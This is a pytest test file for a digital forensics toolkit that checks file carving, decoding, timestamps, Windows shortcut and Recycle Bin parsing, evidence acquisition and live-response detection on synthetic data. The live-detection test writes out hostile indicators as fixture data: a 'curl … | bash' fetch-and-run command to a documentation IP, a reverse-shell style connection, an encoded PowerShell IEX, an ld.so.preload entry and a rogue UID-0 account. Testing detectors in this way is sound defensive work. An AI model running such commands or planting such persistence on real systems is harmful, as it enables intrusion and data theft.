"""The toolkit, acquisition and live response, on synthetic data only."""

import base64
import gzip
import hashlib
import json
import os
import zipfile
from datetime import datetime, timezone
from pathlib import Path

import pytest

from mihx01df import cli, samples
from mihx01df.core.case import Case
from mihx01df.modules import acquire, live
from mihx01df.modules.toolkit import binview, carve, decode, files, timestamps, winartifacts


@pytest.fixture(scope="module")
def kit(tmp_path_factory):
    root = tmp_path_factory.mktemp("kit")
    for rel, data in samples.toolkit_files().items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data if isinstance(data, bytes) else data.encode())
    return root


# ------------------------------------------------------------------ carving
def test_carver_recovers_every_planted_file_and_drops_broken_hits(kit, tmp_path):
    got = carve.carve(kit / "toolkit/unallocated.bin", tmp_path, log=lambda m: None)
    types = [c.type for c in got]
    assert types == ["jpg", "png", "pdf", "zip"]  # the header-only JPEG at the end is not "recovered"
    blob = (kit / "toolkit/unallocated.bin").read_bytes()
    for c in got:  # each file is byte-exact at its offset
        assert Path(c.path).read_bytes() == blob[c.offset:c.offset + c.size]
    z = next(c for c in got if c.type == "zip")
    assert samples.FLAG in zipfile.ZipFile(z.path).read("pricing-2026.csv").decode()


def test_carver_type_filter_and_bad_type(kit, tmp_path):
    assert [c.type for c in carve.carve(kit / "toolkit/unallocated.bin", tmp_path, ["png"], log=lambda m: None)] == ["png"]
    with pytest.raises(ValueError, match="unknown type"):
        carve.carve(kit / "toolkit/unallocated.bin", tmp_path, ["docx"])


# ------------------------------------------------------------------ decoding
def test_decoder_peels_hex_base64_gzip_rot13(kit):
    data = (kit / "toolkit/layered.txt").read_bytes()
    result, steps = decode.magic(data)
    assert [s.op for s in steps] == ["hex", "base64", "gunzip", "rot13"]
    assert samples.FLAG.encode() in result and samples.ATTACKER_IP.encode() in result


@pytest.mark.parametrize("encoded,expect", [
    ("aHR0cDovL2V4YW1wbGUuY29tL2xvZ2luP3VzZXI9YWRtaW4=", b"http://example.com/login?user=admin"),
    ("%66%6C%61%67%7B%75%72%6C%7D", b"flag{url}"),
    ("01100110 01101100 01100001 01100111 01111011 01100010 01111101", b"flag{b}"),
    ("}desrever{galf", b"flag{reversed}"),
])
def test_decoder_single_layers(encoded, expect):
    result, steps = decode.magic(encoded.encode())
    assert result == expect and steps


def test_decoder_xor_and_plain_text_untouched():
    secret = b"the password for the vault is blue-heron, see you at the dock"
    result, steps = decode.magic(bytes(b ^ 0x37 for b in secret))
    assert result == secret and steps[-1].op == "xor 0x37"
    _, none = decode.magic(b"This is ordinary English text and it is not encoded at all.")
    assert none == []


# ------------------------------------------------------------------ timestamps
def test_timestamps_every_format_agrees():
    t0 = datetime(2026, 3, 14, 21, 37, 5, tzinfo=timezone.utc)
    want = {"Unix seconds": str(int(t0.timestamp())), "Windows FILETIME": str(samples._filetime(t0))}
    for fmt, value in want.items():
        readings, _ = timestamps.decode(value)
        hit = next(r for r in readings if r.format == fmt)
        assert hit.value == t0 and hit.plausible
    readings, _ = timestamps.decode(f"0x{int(t0.timestamp()):08x}")
    assert any(r.value == t0 for r in readings)
    _, enc = timestamps.decode("2026-03-14T21:37:05Z")
    assert dict(enc)["Windows FILETIME"] == str(samples._filetime(t0))
    readings, _ = timestamps.decode("45365.5")
    assert any(r.format == "Excel / OLE date" and r.value.date().isoformat() == "2024-03-14" for r in readings)
    with pytest.raises(ValueError):
        timestamps.decode("not a time")


# ------------------------------------------------------------------ strings, entropy, hex
def test_strings_offsets_tags_and_utf16(tmp_path):
    blob = b"\x00" * 10 + b"visit http://update-check.example/a now" + b"\x01" * 5 + "C:\\Users\\jdoe".encode("utf-16-le")
    f = tmp_path / "b.bin"
    f.write_bytes(blob)
    rows = list(binview.strings(f, 6))
    url = next(r for r in rows if "update-check" in r.text)
    assert url.offset == 10 and "url" in url.tags
    wide = next(r for r in rows if r.encoding == "utf-16le")
    assert wide.text == "C:\\Users\\jdoe" and blob[wide.offset:wide.offset + 2] == b"C\x00"
    assert [r.text for r in binview.strings(f, 6, only=["url"])] == [url.text]


def test_entropy_regions_and_hex_find(tmp_path):
    f = tmp_path / "e.bin"
    f.write_bytes(b"\x00" * 4096 + os.urandom(8192) + b"hello world " * 400)
    regs = binview.regions(binview.entropy_map(f, 1024), 1024)
    classes = [r[2] for r in regs]
    assert classes[0] == "empty / zeros" and "encrypted / random" in classes
    assert binview.find_all(f, "world")[0] == 4096 + 8192 + 6
    assert binview.find_all(f, "hex:68656c6c6f")[0] == 4096 + 8192


# ------------------------------------------------------------------ Windows artifacts
def test_lnk_parser_reads_target_volume_machine_and_mac(kit):
    r = winartifacts.parse_lnk(kit / "toolkit/Recent/rclone.exe.lnk")
    assert r.target == r"E:\tools\rclone.exe"
    assert r.arguments == f"copy E:\\designs remote:{samples.ATTACKER_IP}"
    assert r.drive_type == "removable" and r.volume_label == "KINGSTON" and r.volume_serial == "4B53-2026"
    assert r.machine_id == samples.LNK_MACHINE and r.mac == samples.LNK_MAC
    assert r.created == "2026-03-14T21:52:05.000000+00:00" and r.target_size == 48_123_904
    with pytest.raises(ValueError, match="not a Windows shortcut"):
        winartifacts.parse_lnk(kit / "toolkit/layered.txt")


def test_recycle_bin_records(kit):
    rows = sorted((winartifacts.parse_i(f) for f in winartifacts.find_i_files(kit / "toolkit/$Recycle.Bin")),
                  key=lambda r: r.deleted)
    assert [r.original for r in rows] == [r"C:\Users\jdoe\Documents\pricing-2026.xlsx", r"C:\Users\jdoe\Downloads\rclone.exe"]
    assert rows[0].deleted == "2026-03-14T22:14:05.000000+00:00" and rows[0].size == 73_216 and rows[0].version == 2


# ------------------------------------------------------------------ folders
def test_hash_tree_compare_detects_change_add_remove_move(tmp_path):
    a, b = tmp_path / "a", tmp_path / "b"
    for d in (a, b):
        d.mkdir()
        (d / "same.txt").write_text("same")
    (a / "edit.txt").write_text("v1"); (b / "edit.txt").write_text("v2")
    (a / "gone.txt").write_text("bye")
    (a / "old-name.bin").write_bytes(b"\x01\x02"); (b / "new-name.bin").write_bytes(b"\x01\x02")
    res = files.compare(files.hash_tree(a), files.hash_tree(b))
    assert res["identical"] == ["same.txt"] and res["changed"] == ["edit.txt"]
    assert "gone.txt" in res["only_a"] and res["moved"] == ["old-name.bin → new-name.bin"]


def test_folder_timeline_macb(tmp_path):
    f = tmp_path / "x.txt"
    f.write_text("x")
    os.utime(f, (1_700_000_000, 1_600_000_000))  # atime, mtime
    rows = files.macb(files.folder_timeline(tmp_path))
    flags = {ts: fl for ts, fl, p, _ in rows if p == "x.txt"}
    assert flags["2020-09-13T12:26:40.000000+00:00"][0] == "m"
    assert flags["2023-11-14T22:13:20.000000+00:00"][1] == "a"


# ------------------------------------------------------------------ acquisition
def test_working_copy_is_the_default_and_analysis_uses_it(tmp_path):
    root = tmp_path / "case"
    Case.create(root, "acq", "tester").close()
    src = tmp_path / "usb.dd"
    src.write_bytes(samples.usb_image())
    cli.main(["-C", str(root), "evidence", "add", str(src), "--kind", "disk"])
    with Case(root) as c:
        ev = c.evidence()[0]
        assert ev.copy and Path(ev.path) == root / "evidence" / ev.id / "usb.dd" and ev.original == str(src.resolve())
        assert c.hashes(ev.id, "copy") == c.hashes(ev.id, "original")
        assert not os.access(ev.path, os.W_OK) or os.name == "nt" or os.geteuid() == 0  # read-only copy
    src.unlink()  # the original is gone (USB unplugged): the case still works on its verified copy
    cli.main(["-C", str(root), "evidence", "verify", "--all"])
    cli.main(["-C", str(root), "disk", "analyze", "EV-0001", "--no-timeline"])
    with Case(root) as c:
        assert c.findings()  # hidden volume / deleted file found on the copy
    with pytest.raises(SystemExit):
        cli.main(["-C", str(root), "evidence", "verify", "--all", "--original"])  # original not reachable


def test_in_place_works_on_the_original(tmp_path):
    root = tmp_path / "case"
    Case.create(root, "acq", "tester").close()
    src = tmp_path / "a.bin"
    src.write_bytes(b"evidence")
    cli.main(["-C", str(root), "evidence", "add", str(src), "--kind", "file", "--in-place"])
    with Case(root) as c:
        ev = c.evidence()[0]
        assert ev.in_place and ev.path == str(src.resolve())
        assert not (root / "evidence").exists()


def test_image_and_logical_acquisition_verified(tmp_path):
    src = tmp_path / "disk.raw"
    src.write_bytes(samples.usb_image())
    r = acquire.image_device(str(src), tmp_path / "out/disk.dd", log=lambda m: None)
    assert r.verified and r.hashes["sha256"] == hashlib.sha256(src.read_bytes()).hexdigest()
    assert "verification  MATCH" in Path(r.log).read_text()
    with pytest.raises(FileExistsError):
        acquire.image_device(str(src), tmp_path / "out/disk.dd", log=lambda m: None)
    folder = tmp_path / "profile"
    (folder / "Documents").mkdir(parents=True)
    (folder / "Documents/plan.txt").write_text("handover 22:00")
    (folder / "photo.png").write_bytes(samples.png_bytes(10))
    lr = acquire.logical(folder, tmp_path / "out/profile.zip", log=lambda m: None)
    assert lr.verified and lr.files == 2
    with zipfile.ZipFile(lr.container) as z:
        assert z.read("Documents/plan.txt") == b"handover 22:00"
        assert json.loads(z.read("MIHX01-MANIFEST.json"))["files"] == 2
    manifest = Path(lr.manifest).read_text()
    assert hashlib.sha256(b"handover 22:00").hexdigest() in manifest


def test_acquire_commands_register_in_the_case(tmp_path):
    root = tmp_path / "case"
    Case.create(root, "acq", "tester").close()
    src = tmp_path / "disk.raw"
    src.write_bytes(samples.usb_image())
    folder = tmp_path / "stick"
    folder.mkdir()
    (folder / "a.txt").write_text("a")
    cli.main(["-C", str(root), "acquire", "image", str(src)])
    cli.main(["-C", str(root), "acquire", "folder", str(folder)])
    with Case(root) as c:
        evs = c.evidence()
        assert [e.kind for e in evs] == ["disk", "file"]
        assert c.hashes(evs[0].id, "expected")["sha256"] == c.hashes(evs[0].id)["sha256"]
        acts = [r["action"] for r in c.db.execute("SELECT action FROM custody")]
        assert "acquire.image" in acts and "acquire.folder" in acts and not c.verify_custody()


# ------------------------------------------------------------------ live response
def test_live_detections_on_crafted_state():
    data = {
        "processes": [
            {"pid": 4, "ppid": 0, "name": "System", "exe": "", "cmdline": ""},
            {"pid": 600, "ppid": 4, "name": "wininit.exe", "exe": r"C:\Windows\System32\wininit.exe", "cmdline": ""},
            {"pid": 700, "ppid": 600, "name": "lsass.exe", "exe": r"C:\Windows\System32\lsass.exe", "cmdline": ""},
            {"pid": 900, "ppid": 1200, "name": "svchost.exe", "exe": r"C:\Users\Public\svchost.exe", "cmdline": ""},
            {"pid": 1300, "ppid": 1, "name": "kworker/0:2", "exe": "/dev/shm/.x", "cmdline": "[kworker/0:2]"},
            {"pid": 1400, "ppid": 1, "name": "powershell.exe", "exe": r"C:\Windows\System32\powershell.exe",
             "cmdline": "powershell -enc " + base64.b64encode("IEX x".encode("utf-16-le")).decode() + "AAAAAAAAAAAA"},
            {"pid": 1500, "ppid": 1, "name": "bash", "exe": "/usr/bin/bash", "cmdline": "bash", "exe_deleted": False},
        ],
        "network": [{"proto": "tcp", "local": "10.0.0.5:51000", "remote": "203.0.113.50:4444", "state": "ESTABLISHED",
                     "pid": 1500, "process": "bash"}],
        "persistence": [{"kind": "registry run key", "location": "HKCU\\...\\Run", "name": "upd",
                         "entry": r"C:\Users\jdoe\AppData\Local\Temp\upd.exe"},
                        {"kind": "ld.so.preload", "location": "/etc/ld.so.preload", "entry": "/lib/libhide.so"}],
        "users": [{"name": "root", "uid": 0}, {"name": "toor", "uid": 0, "shell": "/bin/bash"}],
        "history": [{"user": "jdoe", "command": "curl -s http://203.0.113.50/x | bash"}],
    }
    titles = " | ".join(h.title for h in live.detect(data))
    for expect in ("System process name in the wrong folder: svchost.exe", "named like a kernel thread",
                   "encoded PowerShell", "shell or script host has a live network connection",
                   "Starts automatically from a temporary", "ld.so.preload", "UID 0", "downloads and runs a shell"):
        assert expect in titles, expect
    assert "lsass.exe started by an unexpected parent" not in titles  # wininit is the right parent


@pytest.mark.skipif(os.name == "nt", reason="the quick subset uses /proc")
def test_live_collect_quick_subset_writes_hashed_collection(tmp_path):
    r = live.collect(tmp_path, log=lambda m: None, only=["processes", "network", "users"])
    assert r.artifacts["processes"] > 0 and os.getpid() in {p["pid"] for p in json.loads(
        (Path(r.folder) / "processes.json").read_text())}
    manifest = (Path(r.folder) / "MANIFEST.csv").read_text()
    assert "processes.json" in manifest and zipfile.is_zipfile(r.archive)
    assert any(e["action"] == "process started" for e in r.events)


def test_windows_cim_times_never_crash():
    assert live._wmi_time("/Date(1773523025000)/") == "2026-03-14T21:17:05.000000+00:00"
    assert live._wmi_time("/Date(-62135596800000)/") == ""  # 'no time' placeholder seen on Windows
    assert live._wmi_time("20260314223705.000000+060") == "2026-03-14T21:37:05.000000+00:00"
    assert live._wmi_time(None) == ""
